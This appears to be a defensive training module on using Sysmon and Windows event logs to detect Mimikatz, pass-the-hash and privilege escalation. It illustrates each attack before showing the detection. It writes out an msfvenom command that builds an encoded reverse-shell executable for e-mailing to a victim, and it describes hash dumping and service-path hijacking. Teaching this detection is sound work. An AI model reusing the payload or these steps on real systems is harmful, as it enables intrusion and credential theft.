<!-- htb-academy-module: 372 -->

# Introduction and Set Up of Sysmon
---

## 1. Introduction


One of the most essential activities of information systems is to keep a log record. Thanks to the log records, it is possible to find out when, how, and from where an attack on the system was made.

Throughout the article, the use of the Sysmon tool developed by Microsoft and the analysis of several types of attacks frequently seen in Windows operating systems will be introduced.


---
## 2. Sysmon


Sysmon (system monitor) is a tool developed by Microsoft that records the activities on the system it is installed on.


#### 2.1. Setup


`Sysmon:` https://docs.microsoft.com/en-us/sysinternals/downloads/sysmon.

Then, by going to the directory where the downloaded file is located with “cmd”, the installation is done in default settings with the command `Sysmon.exe -i -accepteula`.

![](images/module-372-010.png)


#### 2.2. Configuration


When Sysmon is installed, it installs with its own default configuration file. However, it is also possible for the user to create their own configuration file. Sysmon uses XML file format for configuration.

![](images/module-372-009.png)

There are 2 main sections for the configuration file : HashAlgorithms and EventFiltering.

Processes created in the HashAlgorithms section are used to specify which hash algorithms to use, while EventFiltering is used to identify specifically monitored or excluded events.

The following patterns are used to include or exclude events. “include” statements are used to include and “exclude” statements are used to exclude.


![](images/module-372-008.png)


The tags used in filtering are indicated in the image below.


![](images/module-372-007.png)


In the example below, Sysmon will not do any logging during the creation of the process.

![](images/module-372-006.png)

`condition` types and features:

![](images/module-372-005.png)


#### 2.3. Events


The records created by Sysmon can be accessed via Event Viewer by clicking `Applications and Services Logs/Microsoft/Windows/Sysmon/Operational`.

![](images/module-372-004.png)

The meanings of the Event IDs in the records are provided in the image below.

![](images/module-372-003.png)


#### 2.4. Hashes


Most records show the hash values ​​of the process. If a suspicious record is seen, the relevant hash can be searched through sites such as virustotal.

![](images/module-372-002.png)

![](images/module-372-001.png)


# Detecting Mimikatz with Sysmon
---

## Sysmon


Sysmon is a tool developed by Microsoft that provides the activities of the device to be recorded. It includes detailed information for activities such as processes and network connections and ensures that abnormal situations can be detected. Detailed information for installation and configuration can be found on Microsoft's website.

https://docs.microsoft.com/en-us/sysinternals/downloads/sysmon


---
## Mimikatz


It is a tool to obtain passwords from memory in Windows systems.

`Mimikatz :`https://github.com/gentilkiwi/mimikatz

We will talk about 3 different ways to detect mimikatz in the system using Sysmon:

- Monitoring files named Mimikatz

- Monitoring hash

- Tracking the ”lsass.exe”


#### Monitoring files named Mimikatz


Monitoring the files named "mimikatz" created in the system is an option for detection. However, the file name can be changed easily, so it is easy to bypass.

Sysmon configuration:

![](images/module-372-018.png)

Sysmon output:

![](images/module-372-017.png)

Looking at the output, it is understood that the "mimikatz.exe" file is extracted from the compressed file.


#### Monitoring Hash


When a process with hash values belonging to Mimikatz is started, Sysmon can be made to generate a warning. Since the hash value will be renewed with a small change in the file, this method is not very healthy either.

Looking at the hash value of "mimikatz.exe", it is seen that it is "010D11288BAF561F633D674E715A2016".

![](images/module-372-016.png)

The hash value will change when a small addition is made to the file.

![](images/module-372-015.png)

Configuration required to see if the file with the hash value "010D11288BAF561F633D674E715A2016" is executed:

![](images/module-372-014.png)

Sysmon output:

![](images/module-372-013.png)


#### Tracking ”lsass.exe”


Mimikatz uses lsass.exe to capture passwords. With the monitoring of "lsass.exe", the processes that use it are also recorded. This way, not only mimikatz but all suspicious processes that use lsass.exe are recorded.

`Configuration`:

![](images/module-372-012.png)

Processes that call "lsass.exe" for legal activities can be excluded to achieve more effective results.

Sysmon output:

![](images/module-372-011.png)


# Detecting Pass The Hash with Sysmon
---

## Pass The Hash


Pass the hash is an attack targeting Windows systems that allows the attacker to connect to the target using a hash instead of using a password.

Password hashes are available on Lsass.exe and various tools such as Gsecdump, pwdump7, mimikatz, and Metasploit hashdump module have been produced to obtain the hash. When these tools are run by authorized users, the desired data is obtained.


#### 3.1. Example Attack


In order to establish the first contact with the target system, malware is sent to the victim via e-mail or other methods. For this attack, the malware was created with msfvenom.

![](images/module-372-032.png)

(Created reverse shell with msfvenom)

Command:

msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp lhost=192.168.2.120 lport=4343 -b '\x00' -e x86/shikata_ga_nai -f exe -o shell.exe


After the malware is sent to the victim, the meterpreter session is expected.

![](images/module-372-031.png)

(Waiting for the victim to open the file)


The meterpreter session starts when the target person opens the file.


![](images/module-372-030.png)

After the session, the hashdump module is used to obtain password hashes, but the process cannot be performed because the necessary privileges are not available.

![](images/module-372-029.png)

In this case, it is necessary to upgrade the privileges on the target system.

With the "ps" command, the processes running on the system are listed and the process running with NT AUTHORITY\SYSTEM authority is searched.

![](images/module-372-028.png)

After the relevant process is found, it is switched to the process with the "migrate" command, and its system privileges are accessed.

![](images/module-372-027.png)

After having the highest privileges to be reached, password hashes are obtained with the hashdump module.

![](images/module-372-026.png)

After the hashes are obtained, the relevant data is loaded into the psexec module in Metasploit and the attack is started and the system is accessed by the admin user.

![](images/module-372-025.png)

![](images/module-372-024.png)

As you can see, with the pass-the-hash attack, it is possible to switch using the hash value even though the admin user's password is unknown.

![](images/module-372-023.png)


#### 3.2. Detection of the Attack


Since normal behavior is exhibited on the network with the Pass the hash attack, it will be very problematic to examine the network traffic in the detection of the attack. For this reason, it is more reasonable to examine the log records with the "Event Viewer".

First of all, in order to ensure that the session records are kept, open the "Local Group policy editor" and check whether the Success and Failure options are active in the "Audit account logon events" section.

![](images/module-372-022.png)

Then, the user session records are examined with the Event Viewer.

![](images/module-372-021.png)

While searching here, firstly the records with the "event id" of 4624 are examined. The records with the ID 4624 represent the sessions that have successfully logged into the system.

Continue with the remaining records with a "Logon type" of 3. Logon type 3 represents connecting to the system from another place in the network.

“Security ID” is usually “NULL SID” in pass hash attacks.

In addition to these extractions, records with "Logon Process" NtLmSsP and "Key Length" 0 are searched. In a normal connection like RDP, the key length is 128 bits.

After the mentioned extractions are done, the pass the hash attacks on the system will be detected.

![](images/module-372-020.png)

![](images/module-372-019.png)

There are all indications of the attack in the recording seen in the images above. In addition to these, the fact that the Workstation name in the 2nd image is a random expression is also noteworthy.

As a result, it is understood that the attacker with an IP address of 192.168.2.120 has infiltrated the system as an “admin” user with a pass-the-hash attack.

We talked about how to detect an attacker who has infiltrated the system with the "Pass The Hash" method, with the login event logs. Thanks to Sysmon, the post-exploitation activities of the intruder can be easily caught. As mentioned in the previous topics, the processes created and their details can be accessed thanks to the "ID: 1 - Process Create" log. It is necessary to follow the other logs that Sysmon offers, as it will be easier to catch abnormal activities with the "Process Create" logs, this log is more focused on.

In short, thanks to Sysmon, we follow the steps taken by the attacker in the system step by step.


# Detecting Privilege Escalation with Sysmon
---

## Privilege Escalation


Accessing high-level privileges by using errors or misconfigurations on the system is defined as privilege escalation. Some privilege escalation techniques are discussed below.


#### 4.1. Weak Service Permissions


When service permissions are given to users that they do not need to have, privileges such as starting, stopping, and changing the settings of the services are also granted.

Below is an example of a privilege escalation related to service permissions.

The "Ali" user, who does not have any authority in the system, starts to examine the services on the system and the 'UPDATE' service draws his attention.

![](images/module-372-050.png)

![](images/module-372-049.png)

It examines the permissions of the service with the "accesschk" tool and sees that everyone has the right to change the service.

![](images/module-372-048.png)

Then, it changes the path of the file that the 'UPDATE' service runs, directs it to the malware it created, and starts the service.

![](images/module-372-047.png)

![](images/module-372-046.png)

And the system, which was run with system privileges, opened the malicious software that the attacker had created, allowing the attacker to access the system privileges.

![](images/module-372-045.png)

Looking at the log records with Sysmon, it is seen that the Register with the Event ID 13 has been changed. The updated file shows the changes made on it.

![](images/module-372-044.png)

To understand how the relevant change was made, the previous log records should be examined.

![](images/module-372-043.png)

The attacker who made the changes started the service and also ran the malware and gained system privileges.

![](images/module-372-042.png)

Looking at the records with Event ID 3, it is seen that a connection is opened to the attacker with NT AUTHORITY\SYSTEM privileges.

![](images/module-372-041.png)


#### 4.2. Insecure Registry Permissions


The right to modify the registry should only be given to authorized users. In the example below, the "Authenticated Users" group has been given full authorization for the "UPDATE" service.

![](images/module-372-040.png)

User “Ali”, who does not have full authority in the system, changes the ImagePath value of the relevant service and directs him to the malware he created.

![](images/module-372-039.png)

When the service is started, the attacker will have reached NT AUTHORITY\SYSTEM privileges on the target system through his own server.

![](images/module-372-038.png)

Looking at the Sysmon logs, it can be verified that user Ali attempted to modify the registry via cmd.

![](images/module-372-037.png)

The change made by the user Ali was accepted since the logged-in users have the right to make changes on the registry. The event ID being 13 indicates that the change has been recorded.

![](images/module-372-036.png)


#### 4.3. Metasploit Getsystem Command


After obtaining the meterpreter session in Metasploit, the privilege escalation is attempted with the "getsystem" command.

![](images/module-372-035.png)

Looking at the records with Sysmon, the service consisting of a random expression was created and started to be revived with cmd.exe. Thus, cmd was accessed with "NT AUTHORITY\SYSTEM" privileges.

![](images/module-372-034.png)

![](images/module-372-033.png)


---
## Conclusion


How to analyze the activities on the system with Sysmon is discussed. At the same time, it is also discussed how to detect and analyze popular attacks against Windows with Sysmon.


# Log Analysis with Sysmon Quiz
---

<div style="width:100%;display:flex;flex-direction:column;gap:8px;min-height:635px;"><iframe src="https://app.letsdefend.io/gtbiodrbmpsl/quiz/log-analysis-with-sysmon-quiz"style="flex:1;" frameBorder="0" allowfullscreen></iframe></div>


